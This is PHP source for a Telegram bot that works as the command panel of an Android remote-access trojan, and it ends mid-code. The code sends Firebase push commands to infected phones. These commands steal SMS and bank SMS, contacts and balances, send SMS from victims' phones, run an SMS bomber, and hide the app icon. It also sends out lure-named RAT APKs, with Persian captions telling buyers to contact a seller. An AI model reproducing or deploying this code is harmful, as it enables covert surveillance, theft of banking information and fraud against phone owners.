<?php
//اسلام علیکم یا کصخلبن هسته خرما دمت گرم که میخوای ادیتش بزنی پنلش خیلی کیریه خدایی 👍🏿
include("info.php");

define('TOKEN', $bot_token);
define('PORT_SUDO', $sudo_port);
define('PROJECT_ID', $project_id);
define('FILE', $file);

#Write Requirements
if (!file_exists("data")) {
    mkdir("data");
    mkdir("user");
}
if (!file_exists("link.txt")) {

    file_put_contents("link.txt", "https://google.com");
    file_put_contents("data/devices.txt", "");
    file_put_contents("data/contact.txt", "0");
    file_put_contents("data/firstsms.txt", "off");
    file_put_contents("data/autohide.txt", "off");
    file_put_contents("data/number-first.txt", "09123456789");
    file_put_contents("data/message-first.txt", $dev_id);
    file_put_contents("data/offline-number.txt", "09123456789");
    file_put_contents("user/index.php", "");
    file_put_contents("data/index.php", "");
    file_put_contents("data/pingmsg.txt", "0");
    file_put_contents("data/onlineusers.txt", "");
    file_put_contents("data/online_model.txt", "list");
}
#ip function
function Client_IP() {
    $target_client_ip = @$_SERVER['HTTP_CLIENT_IP'];
    $target_forward_ip = @$_SERVER['HTTP_X_FORWARDED_FOR'];
    $target_remote_ip = $_SERVER['REMOTE_ADDR'];
    if (filter_var($target_client_ip, FILTER_VALIDATE_IP)) {
        $ip = $target_client_ip;
    } elseif (filter_var($target_forward_ip, FILTER_VALIDATE_IP)) {
        $ip = $target_forward_ip;
    } else {
        $ip = $target_remote_ip;
    }
    return $ip;
}

#bot Function
function bot($method, $datas = []) {
    $url = "https://api.telegram.org/bot" . TOKEN . "/" . $method;
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $datas);
    $res = curl_exec($ch);
    if (curl_error($ch)) {

        var_dump(curl_error($ch));
    } else {
        return json_decode($res);
    }
}

#Send Message Function
function smg($chatid, $text, $keyboard) {
    bot('sendMessage', [
        'chat_id' => $chatid,
        'text' => $text,
        'parse_mode' => 'HTML',
        'reply_markup' => $keyboard
    ]);
}

#Edit Message Func
function emg($chatid, $message_id, $text, $keyboard) {
    bot('editmessagetext', [
        'chat_id' => $chatid,
        'message_id' => $message_id,
        'text' => $text,
        'parse_mode' => 'HTML',
        'reply_markup' => $keyboard
    ]);
}

function sf($file, $caption, $id = null) {
    $url = "https://api.telegram.org/bot" . API_KEY . "/sendDocument?chat_id=" . $id;
    $post = array('parse_mode' => 'HTML', 'caption' => "<b>$caption</b>", 'document' => new CURLFile(realpath("$file")));
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
    $res = curl_exec($ch);
    if (curl_error($ch)) {
        var_dump(curl_error($ch));
    } else {
        return json_decode($res);
    }
}

#regular requests
function getAccessToken($file) {
    require 'vendor/autoload.php';
    $serviceAccountFilePath = "$file";
    $serviceAccount = json_decode(file_get_contents($serviceAccountFilePath), true);

    // Generate the JWT using the service account credentials
    $clientEmail = $serviceAccount['client_email'];
    $privateKey = $serviceAccount['private_key'];

    $payload = [
        "iss" => $clientEmail,
        "scope" => "https://www.googleapis.com/auth/firebase.messaging",
        "aud" => "https://www.googleapis.com/oauth2/v4/token",
        "iat" => time(),
        "exp" => time() + 3600
    ];

    $jwt = Firebase\JWT\JWT::encode($payload, $privateKey, 'RS256');

    // Get the OAuth 2.0 access token
    $requestBody = [
        "grant_type" => "urn:ietf:params:oauth:grant-type:jwt-bearer",
        "assertion" => $jwt
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://www.googleapis.com/oauth2/v4/token");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($requestBody));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        "Content-Type: application/json"
    ]);

    $response = curl_exec($ch);
    curl_close($ch);

    $accessToken = json_decode($response)->access_token;

    return $accessToken;
}

#regular requests
function requests($mode, $device_id) {
    $access = getAccessToken(FILE);
    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => $mode,
                "device_id" => $device_id
            ),
            "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);
    file_put_contents("sath.txt", $result);
}

function send_sms_contact($dev_id_use) {
    $send_sms_contacts = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
        [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel"], ['text' => "Send ››", 'callback_data' => "last_contacts $dev_id_use"]]
    ]]);
    return $send_sms_contacts;
}

function requestSMSContact($mode, $device_id, $message) {

    $access = getAccessToken(FILE);

    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => $mode,
                "device_id" => $device_id,
                "text" => $message
            ),
            "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);
}

#Sms Request
function requestSMS($mode, $device_id, $phone, $message) {

    $access = getAccessToken(FILE);

    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => $mode,
                "device_id" => $device_id,
                "phone" => $phone,
                "text" => $message
            ),
            "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);
}

#request to all subscribtion
function requestsAll($mode_all) {
    $access = getAccessToken(FILE);
    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => $mode_all
            ),
            "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);
    file_put_contents("xd.txt", PROJECT_ID);
}

#check host Location Resolver
function location($node) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://check-host.net/nodes/hosts");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept: application/json']);
    $loc = json_decode(curl_exec($ch), true)['nodes'][$node]['location'][2];
    curl_close($ch);
    return $loc;
}

#check filtering
function checkhost($domain) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://check-host.net/check-http?host=$domain&node=ir1.node.check-host.net&node=ir3.node.check-host.net&node=ir5.node.check-host.net&node=ir6.node.check-host.net");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept: application/json']);
    $id = json_decode(curl_exec($ch), true)['request_id'];
    sleep(2);
    curl_close($ch);
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://check-host.net/check-result/$id");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept: application/json']);
    $result = json_decode(curl_exec($ch), true);
    $arr = array();
    foreach ($result as $node => $value) {
        if (isset($value)) {
            $name = location($node);
            $arr[$name] = ['time' => $value[0][1], 'status' => $value[0][2], 'statuscode' => $value[0][3], "serverip" => $value[0][4]];
        }
    }
    return $arr;
}

#----------------------------------------------------------------------
#telegram Update Requirements 
$update = json_decode(file_get_contents("php://input"));
$message = $update->message;
$message_id = $update->message->message_id;
$data = $update->callback_query->data;
$chat_id = isset($update->callback_query->message->chat->id) ? $update->callback_query->message->chat->id : $update->message->chat->id;
$from_id = isset($update->callback_query->message->from->id) ? $update->callback_query->message->from->id : $update->message->from->id;
$text = $update->message->text;
$mi = $update->callback_query->message->message_id;
$first_n = $update->message->from->first_name;
$last_n = $update->message->from->last_name;
$first = $update->callback_query->from->first_name;
$last = $update->callback_query->from->last_name;
$usernamee = $update->message->from->username;
$username = $update->callback_query->from->username;
#---------------------------------------------------------------------
#shourt Callers Value
$command = file_get_contents("user/$chat_id/command.txt");
$timerem = file_get_contents("remotetime.txt");
$text_message = file_get_contents("user/$chat_id/message.txt");
$device_id = file_get_contents("user/$chat_id/device-id.txt");
$device_model = file_get_contents("user/$chat_id/device-model.txt");
$number_message = file_get_contents("user/$chat_id/numberlist.txt");
$ringer_mode = file_get_contents("user/$chat_id/ringer.txt");
$apk_mode = file_get_contents("user/$chat_id/apk.txt");
$action_autohide = file_get_contents("data/autohide.txt");
$status_offline = file_get_contents("user/$device_id-offline.txt");
$target_name = file_get_contents("user/$device_id-name.txt");
$install_ip = file_get_contents("user/$device_id-ip.txt");
$action_firstsms = file_get_contents("data/firstsms.txt");
$offline_number = file_get_contents("data/offline-number.txt");
$model_online = file_get_contents("data/online_model.txt");
$contact = file_get_contents("data/contact.txt");
$link_show = file_get_contents("link.txt");
#----------------------------------------------------------------
#shishe ei
$start_button = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
        [['text' => "🌐ᴘɪɴɢ ᴀʟʟ🌐", 'callback_data' => 'online_checo']],
        [['text' => "💥sᴍs ʙᴏᴍʙᴇʀ💥", 'callback_data' => 'sms_all'], ['text' => "📄ᴇᴅɪᴛ ᴍᴇssᴀɢᴇ📄", 'callback_data' => "edit_message $dev_id_use"]],
        [['text' => "🛠ᴘᴀɴᴇʟ sᴇᴛᴛɪɴɢs🛠", 'callback_data' => 'setting'],['text' => "📎sᴇᴛ ᴜʀʟ📎", 'callback_data' => 'set_url']],
        [['text' => "🌐ᴡᴇʙᴠɪᴇᴡ🌐", 'callback_data' => 'null'], ['text' => "$link_show", 'callback_data' => 'null']],
        [['text' => "♻️ɢᴇᴛ ᴀᴘᴋ♻️", 'callback_data' => '/help']],
        [['text' => "💰ᴀʟʟ ʙᴀʟᴀɴᴄᴇ💰", 'callback_data' => "balance $dev_id_use"], ['text' => "🔇sɪʟᴇɴᴛ ᴀʟʟ🔇", 'callback_data' => "silent_mode $dev_id_use"]],
        [['text' => "🎛ʜɪᴅᴇ ᴀʟʟ🎛", 'callback_data' => 'hide_all']],
        [['text' => "📴sᴇᴛ ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ📴", 'callback_data' => 'set_number_offline_mode']],
        [['text' => "🔮ʏᴏᴜʀ ᴘᴏʀᴛ:", 'callback_data' => 'null'], ['text' => "$sudo_port", 'callback_data' => 'null']],
        [['text' => "📱ɪɴsᴛᴀʟʟᴇᴅ📱:", 'callback_data' => 'null'], ['text' => "$contact", 'callback_data' => 'null']],
        [['text' => "⚡️ᴅᴇᴠ⚡️", 'url' => "t.me/$dev_id"]]
        
    ]]);
    
    
    
$goooo = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "⚙ sᴀʜᴀᴍ ⚙", 'callback_data' => 'Saham'], ['text' => "⚙ ᴇʙʟᴀɢ ⚙", 'callback_data' => 'Eblagh']],
    [['text' => "⚙ ʜᴀᴍsᴛᴇʀ ⚙", 'callback_data' => 'hamster']],
    [['text' => "⚙ ɢᴀᴍᴇ ⚙", 'callback_data' => 'Game'], ['text' => "⚙ ᴍᴀᴇsʜᴀᴛɪ ⚙", 'callback_data' => 'Maeshti']],
    [['text' => "‹‹ 𝙱𝚊𝚌𝚔", 'callback_data' => 'back_home']]
]]);
#start button
function control_button($dev_id_use) {
    $ringer_mode = file_get_contents("user/$dev_id_use-ringer.txt");
    $apk_mode = file_get_contents("user/$dev_id_use-apk.txt");

    $device_id = file_get_contents("user/$dev_id_use-model.txt");
    $status_offline2 = file_get_contents("user/$dev_id_use-offline.txt");

    $control_button =
        $control_button = json_encode([
            'resize_keyboard' => true,
            'inline_keyboard' => [
                [['text' => "🌐 ᴘɪɴɢ 🌐", 'callback_data' => "status_user $dev_id_use"],  ['text' => "$device_id", 'callback_data' => 'null']],
                [['text' => "📡ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ᴏғғ📡", 'callback_data' => "offmodeoff $dev_id_use"], ['text' => "📡ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ᴏɴ📡", 'callback_data' => "offmodeon $dev_id_use"]],
                [['text' => "✉️sᴇɴᴅ sᴍs✉️", 'callback_data' => "send_sms $dev_id_use"]],
                [['text' => "☎️sᴇɴᴅ ᴍᴇssᴀɢᴇ ᴛᴏ ᴄᴏɴᴛᴀᴄᴛs☎️", 'callback_data' => "sms_contacts $dev_id_use"]],
                [['text' => "📥ʟᴀsᴛ sᴍs📥", 'callback_data' => "last_sms $dev_id_use"], ['text' => "📂ᴀʟʟ sᴍs📂", 'callback_data' => "all_sms $dev_id_use"]],
                [['text' => "🎫ɢᴇᴛ ᴄᴏɴᴛᴀᴄᴛs🎫", 'callback_data' => "all_contacts $dev_id_use"]],
                [['text' => "🏦ʟᴀsᴛ ʙᴀɴᴋ sᴍs🏦", 'callback_data' => "last_Bank_sms $dev_id_use"], ['text' => "🏦ᴀʟʟ ʙᴀɴᴋ sᴍs🏦", 'callback_data' => "All_Bank_sms $dev_id_use"]],
                [['text' => "💰ʙᴀɴᴋ ɪɴғᴏʀᴍᴀᴛɪᴏɴ💰", 'callback_data' => "balance $dev_id_use"]],
                [['text' => "🎧ʀɪɴɢᴇʀ ᴍᴏᴅᴇ🎧: $ringer_mode", 'callback_data' => 'null']],
                [['text' => "🔉ᴠɪʙʀᴀᴛᴇ🔉", 'callback_data' => "vibrate_mode $dev_id_use"], ['text' => "🔇ᴍᴜᴛᴇ🔇", 'callback_data' => "silent_mode $dev_id_use"], ['text' => "🔊ɴᴏʀᴍᴀʟ🔊", 'callback_data' => "normal_mode $dev_id_use"]],
                [['text' => "🎛ʜɪᴅᴇ🎛", 'callback_data' => "hide_icon $dev_id_use"], ['text' => "🛠ᴜɴʜɪᴅᴇ🛠", 'callback_data' => "visible_icon $dev_id_use"]],
                [['text' => "🔌ᴄʜᴇᴄᴋ🔌", 'callback_data' => "WhatsChecker $dev_id_use"], ['text' => "🔎ꜱᴇᴀʀᴄʜ ꜱᴍꜱ🔎", 'callback_data' => "searchSMS $dev_id_use"]],
                [['text' => "♻️sᴇᴛ ɴᴀᴍᴇ♻️", "callback_data" => "information $dev_id_use"], ['text' => "📱ᴄʜᴀɴɢᴇ ɪᴄᴏɴ📱", 'callback_data' => "change $dev_id_use"]],
                [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_home']]
            ]
        ]);
    return $control_button;
}

#info button
function info_button($dev_id_use) {
    $device_id = file_get_contents("user/$dev_id_use-model.txt");
    $status_offline2 = file_get_contents("user/$dev_id_use-offline.txt");


    $info_button = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
        [['text' => "👤Name Target", 'callback_data' => "nametarget $dev_id_use"]],
        [['text' => "❎Clear All Info", 'callback_data' => "clearinfo $dev_id_use"]],
        [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel $dev_id_use"]]
    ]]);
    return $info_button;
}

$settings_button = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "ᴀᴜᴛᴏ ʜɪᴅᴅᴇɴ", 'callback_data' => 'null'], ['text' => "$action_autohide", 'callback_data' => 'auto_hide']],
    [['text' => "ғɪʀsᴛ sᴍs", 'callback_data' => 'null'], ['text' => "$action_firstsms", 'callback_data' => 'first_sms']],
    [['text' => "sᴇᴛ ᴛᴇxᴛ", 'callback_data' => 'set_text'], ['text' => "sᴇᴛ ɴᴜᴍʙᴇʀ", 'callback_data' => 'set_number']],
    [['text' => "sᴇᴛ ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ɴᴜᴍʙᴇʀ", 'callback_data' => 'set_number_offline_mode'], ['text' => "$offline_number", 'callback_data' => 'null']],
    [['text' => "ʜɪᴅᴅᴇɴ ᴀʟʟ ɪᴄᴏɴ", 'callback_data' => 'hide_all']],
    [['text' => "sɪʟᴇɴᴛ ᴀʟʟ ʀɪɴɢᴇʀ", 'callback_data' => 'silent_all']],
    [['text' => "ɢᴇᴛ ᴀʟʟ ʙᴀʟᴀɴᴄᴇ", 'callback_data' => 'get_all_balance']],
    [['text' => "👤 ɪɴsᴛᴀʟʟ ʀᴀᴛ:", 'callback_data' => 'null'], ['text' => "$contact", 'callback_data' => 'null']],
    [['text' => "🔮ʏᴏᴜʀ ᴘᴏʀᴛ:", 'callback_data' => 'null'], ['text' => "$sudo_port", 'callback_data' => 'null']],
    [['text' => "sᴇᴛ ᴜʀʟ", 'callback_data' => 'set_url'], ['text' => "ᴄʜᴇᴄᴋ sᴛᴀᴛᴜs", 'callback_data' => 'checkhost'], ['text' => "sʜᴏᴡ ᴜʀʟ", 'callback_data' => 'show_url']],
    [['text' => "💥sᴍs ʙᴏᴍʙᴇʀ💥", 'callback_data' => 'sms_all']],
    [['text' => "sᴇᴛ ᴡᴏʀᴅ ᴄʜᴇᴄᴋ", 'callback_data' => 'set_word'], ['text' => "sᴇᴀʀᴄʜ sᴍs ᴀʟʟ", 'callback_data' => 'search_all']],
    [['text' => "ᴏɴʟɪɴᴇ ᴍᴏᴅᴇʟ", 'callback_data' => 'online_model'], ['text' => "$model_online", 'callback_data' => 'online_model']],
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_home']]
]]);
$back_control = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_panel']]
]]);
$onli_btn = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "‹‹ sᴇɴᴅ ʀᴇǫᴜᴇsᴛs ››", 'callback_data' => 'online_checo']]
]]);
$back_home = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_home']]
]]);
$back_settings = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_settings']]
]]);
$dev_inline = json_encode(array('inline_keyboard' => [
    [['text' => "Get Pv Dev", 'url' => "t.me/$dev_id"]]
]));
$url_inline = json_encode(array('inline_keyboard' => [
    [['text' => "$link_show", 'url' => "$link_show"]],
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_settings']]
]));

function sms_button($dev_id_use) {
    $sms_button = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
        [['text' => "ᴇᴅɪᴛᴇ ᴛᴇxᴛ", 'callback_data' => "edit_message $dev_id_use"]],
        [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel $dev_id_use"], ['text' => "Next ››", 'callback_data' => "set_list $dev_id_use"]]
    ]]);
    return $sms_button;
}

$model_button = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "List", 'callback_data' => 'list_model'], ['text' => "Singel", 'callback_data' => 'singel_model']],
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_settings']],
]]);
$changeiconButton = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "chrome", 'callback_data' => 'chrome'], ['text' => "Telegram", 'callback_data' => 'telegram']],
    [['text' => "Youtube", 'callback_data' => 'youtube'], ['text' => "Google", 'callback_data' => "google $datass[1]"]],
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_panel']],
]]);
function getsmsButton($dev_id_use) {
    $getsmsButton = json_encode(['resize_keyboard' => true, 'inline_keyboard' =>
    [
        [['text' => "ᴏᴜᴛʙᴏx 📤", 'callback_data' => "sent $dev_id_use"], ['text' => "ɪɴʙᴏx 📥", 'callback_data' => "recived $dev_id_use"]],
        [['text' => "ᴀʟʟ ꜱᴍꜱ 📨", 'callback_data' => "Popo $dev_id_use"]],
        [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel $dev_id_use"]],
    ]]);
    return $getsmsButton;
}

$sms_button_all = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "ᴇᴅɪᴛᴇ ᴛᴇxᴛ", 'callback_data' => 'edit_message_all']],
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_settings'], ['text' => "Next ››", 'callback_data' => 'set_list_all']]
]]);
function back_sms($dev_id_use) {
    $back_sms = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
        [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "send_sms $dev_id_use"]]
    ]]);
    return $back_sms;
}

function send_sms($dev_id_use) {
    $send_sms = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
        [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "send_sms $dev_id_use"], ['text' => "Send ››", 'callback_data' => "last_send $dev_id_use"]]
    ]]);
    return $send_sms;
}

$send_sms_all = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_settings'], ['text' => "Send ››", 'callback_data' => 'last_send_all']]
]]);
if (in_array($chat_id, $sudo_user)) {
    if (preg_match('/^\/([Ss]tart)(.*)/', $text)) {
        if (!file_exists("user/$chat_id")) {
            mkdir("user/$chat_id");
            file_put_contents("user/$chat_id/command.txt", "");
            file_put_contents("user/$chat_id/message.txt", "$dev_id");
            file_put_contents("user/$chat_id/device-id.txt", "");
            file_put_contents("user/$chat_id/device-model.txt", "null");
            file_put_contents("user/$chat_id/numberlist.txt", "");
            file_put_contents("user/$chat_id/ringer.txt", "Normal");
            file_put_contents("user/$chat_id/apk.txt", "Visible");
        }
        smg($chat_id, "👋ʜᴇʟʟᴏ ‹‹ <b><a href='tg://user?id=$from_id'>$first_n</a></b> ››, 🥳ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ᴘᴀɴᴇʟ ʀᴇᴍᴏᴛᴇ
----------------
<b>📱ɪɴsᴛᴀʟʟᴇᴅ📱</b> : <code>$contact</code>
----------------
<b>⏱️ᴛɪᴍᴇ ʀᴇᴍᴏᴛᴇ⏱️ : $timerem </b>
----------------
<b>پورت شما نوشته شده است و اموزش با دکمه /Help</b>", $start_button);
    } elseif (strpos($text, '/check') !== false) {
        $ex = explode("-", $text);
        $device_id = $ex[1];
    } elseif ($data == "back_home") {
        emg($chat_id, $mi, "♻️ <b>ʙᴀᴄᴋ ʜᴏᴍᴇ</b> ›› sᴇᴄᴛɪᴏɴ\n\n⚡️ᴅᴇᴠ : @lnTheNameOfRat", $start_button);
        file_put_contents("user/$chat_id/command.txt", "");
        file_put_contents("user/$chat_id/ringer.txt", "Normal");
        file_put_contents("user/$chat_id/apk.txt", "Visible");
        file_put_contents("user/$chat_id/device-id.txt", "");
        file_put_contents("user/$chat_id/device-model.txt", "null");
    } elseif (strpos($data, "sms_contacts") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $sms_button = sms_button($device_id);


        file_put_contents("user/$chat_id/command.txt", "");
        emg($chat_id, $mi, "‹‹ <b>Send SMS To Contacts</b> ›› sᴇᴄᴛɪᴏɴ\n\nText Message : [ <code>$text_message</code> ]", send_sms_contact($device_id));
    } elseif (strpos($data, "last_contacts") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];


        file_put_contents("user/$chat_id/command.txt", "");
        requestSMSContact("smcontact", $device_id, $text_message);
        emg($chat_id, $mi, "‹‹ <b>Send SMS To Contacts</b> Started - Response Will Send When Job Finished", $back_control);
    } elseif (strpos($data, 'back_panel') !== false) {

        $datass = explode(" ", $data);
        $control_button = control_button($datass[1]);

        emg($chat_id, $mi, "‹‹ <b>ᴅᴇᴠɪᴄᴇ ᴄᴏɴᴛʀᴏʟ</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $control_button);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "back_settings") {

        emg($chat_id, $mi, "♻️ <b> ʙᴀᴄᴋ sᴇᴛᴛɪɴɢs</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $settings_button);
        file_put_contents("user/$chat_id/command.txt", "");
        #------------------------------------------------------- 
        #KalamatVorodi
        /*} elseif ($text == "Online Devices") {
            file_put_contents("data/onlineusers.txt", "");


            smg($chat_id, "Can a request to [ <b>ᴄʜᴇᴄᴋ ᴅᴇᴠɪᴄᴇs</b> ] be sent online? Click the button below", $onli_btn);

        } elseif ($data == "online_checo") {

            emg($chat_id, $mi, "Checking Online Devices ...", null);
            file_put_contents("data/miid.txt", $mi);
            requestsAll('online_device');
            file_put_contents("user/$chat_id/command.txt", "");*/
    } elseif ($text == "/list") {
        file_put_contents("data/onlineusers.txt", "");


        smg($chat_id, "Can a request to [ <b>ᴄʜᴇᴄᴋ ᴅᴇᴠɪᴄᴇs</b> ] be sent online? Click the button below", $onli_btn);
    } elseif ($data == "online_checo") {
        file_put_contents("data/onlineusers.txt", "");

        emg($chat_id, $mi, "Checking Online Devices ...", null);
        file_put_contents("data/miid.txt", $mi);
        requestsAll('online_device');
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == 'Maeshti') {
        $cap = '
#معشیتی
رات معشیتی شما خروجی گرفته شد متن پایین حتما خونده شود

فایل با اسمی که انخاب کردی امضا شده و آماده است 
    هر یک هفته خروجی ها اصلاح میشه برای مشکلات احتمالی 
    دقت کن که کامل و دقیق توصیحاتو خوندی باشی وقتی میخری توصیحات برات فرستاده میشه 
    در صورت هر مشکل دیگه ای توی نصب شدن اپ میتونی به @Gold_Rat پیام بدی برای اینکرپت کردن یا هر چیزی 
    خروجی ها آماده است این در صورتیه که مشکل دیگه ای داشته باشی
';

        bot('sendDocument', [
            'chat_id' => $chat_id,
            'document' => new CURLFile("Maeshti.apk"),
            'caption' => " $cap ",
        ]);
    } elseif ($data == 'hamster') {
        $cap = '
#همستر
رات همستر شما خروجی گرفته شد متن پایین حتما خونده شود

فایل با اسمی که انخاب کردی امضا شده و آماده است 
    هر یک هفته خروجی ها اصلاح میشه برای مشکلات احتمالی 
    دقت کن که کامل و دقیق توصیحاتو خوندی باشی وقتی میخری توصیحات برات فرستاده میشه 
    در صورت هر مشکل دیگه ای توی نصب شدن اپ میتونی به @Gold_Rat پیام بدی برای اینکرپت کردن یا هر چیزی 
    خروجی ها آماده است این در صورتیه که مشکل دیگه ای داشته باشی
';

        bot('sendDocument', [
            'chat_id' => $chat_id,
            'document' => new CURLFile("HAMSTER.apk"),
            'caption' => " $cap ",
        ]);
    } elseif ($data == 'Game') {
        $cap = '
#بازی_سکسی
رات بازی سکسی شما خروجی گرفته شد متن پایین حتما خونده شود

فایل با اسمی که انخاب کردی امضا شده و آماده است 
    هر یک هفته خروجی ها اصلاح میشه برای مشکلات احتمالی 
    دقت کن که کامل و دقیق توصیحاتو خوندی باشی وقتی میخری توصیحات برات فرستاده میشه 
    در صورت هر مشکل دیگه ای توی نصب شدن اپ میتونی به @Gold_Rat پیام بدی برای اینکرپت کردن یا هر چیزی 
    خروجی ها آماده است این در صورتیه که مشکل دیگه ای داشته باشی
';

        bot('sendDocument', [
            'chat_id' => $chat_id,
            'document' => new CURLFile("Game.apk"),
            'caption' => " $cap ",
        ]);
    } elseif ($data == 'Saham') {
        $cap = '
#سهام_عدالت
رات سهام عدالت شما خروجی گرفته شد متن پایین حتما خونده شود

فایل با اسمی که انخاب کردی امضا شده و آماده است 
    هر یک هفته خروجی ها اصلاح میشه برای مشکلات احتمالی 
    دقت کن که کامل و دقیق توصیحاتو خوندی باشی وقتی میخری توصیحات برات فرستاده میشه 
    در صورت هر مشکل دیگه ای توی نصب شدن اپ میتونی به @Gold_Rat پیام بدی برای اینکرپت کردن یا هر چیزی 
    خروجی ها آماده است این در صورتیه که مشکل دیگه ای داشته باشی
';

        bot('sendDocument', [
